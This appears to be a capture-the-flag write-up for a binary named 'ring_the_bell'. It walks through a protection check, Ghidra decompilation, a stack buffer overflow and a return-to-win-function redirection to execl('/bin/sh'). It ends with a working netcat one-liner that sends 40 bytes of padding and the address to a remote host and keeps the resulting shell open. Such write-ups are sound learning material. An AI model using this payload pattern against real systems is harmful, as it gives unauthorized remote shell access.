## Stage I
Check the security settings of the provided binary
```
>>> import pwn
>>> pwn.ELF("./ring_the_bell")
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
>>> 
```
Full RELRO - no GOT hijacking  
No canary - vulnerable on the backward edge  
NX enabled - no shellcode injection; ROP?  
No PIE - fixed address  
SHSTK - prevents backward-edge control flow hijacking; supported on platform?  
IBT - prevents forward-edge control flow hijacking  
Symbols not stripped

## Stage II
Decompile provided binary with Ghidra

Relevant portions of the main function:
```c
  undefined8 local_28;
  undefined8 local_20;
  undefined8 local_18;
  undefined8 local_10;

  local_28 = 0;
  local_20 = 0;
  local_18 = 0;
  local_10 = 0;
  __buf = &local_28;
  read(0,__buf,0x60);
```
Imperfect decompilation makes 32-byte, contiguous block of memory appear split
into four equal sections at 0x28, 0x20, 0x18, and 0x10.  
Reading 0x60 (96) bytes into a 32-byte buffer is an obvious stack buffer
overflow opportunity.  
This targets the backward edge, so it fits the profile from Stage I
(disregarding SHSTK).  
The payload will require 0x28 (40) bytes of padding and the redirection address.

## Stage III
Identify redirection target

Relevant win function:
```c
void bell(void)
{
  execl("/bin/sh","sh",0);
  return;
}
```
Function address - `0040176d`  
In little endian, this 8-byte address is `\x6d\x17\x40\x00\x00\x00\x00\x00`  
As noted in Stage I, with PIE disabled, this function is static

## Stage IV
Exploit

```bash
(printf 'A%.0s' {1..40}; printf '\x6d\x17\x40\x00\x00\x00\x00\x00\n'; cat) | nc <IP> <PORT>
```

The first portion prints forty `A` characters as padding.  
The second portion prints the redirection address.  
The third portion leaves the connection open to allow follow-on commands to the
`/bin/sh` process executed by the `bell` function.  
All of this gets piped to netcat, which opens the connection and sends payload.
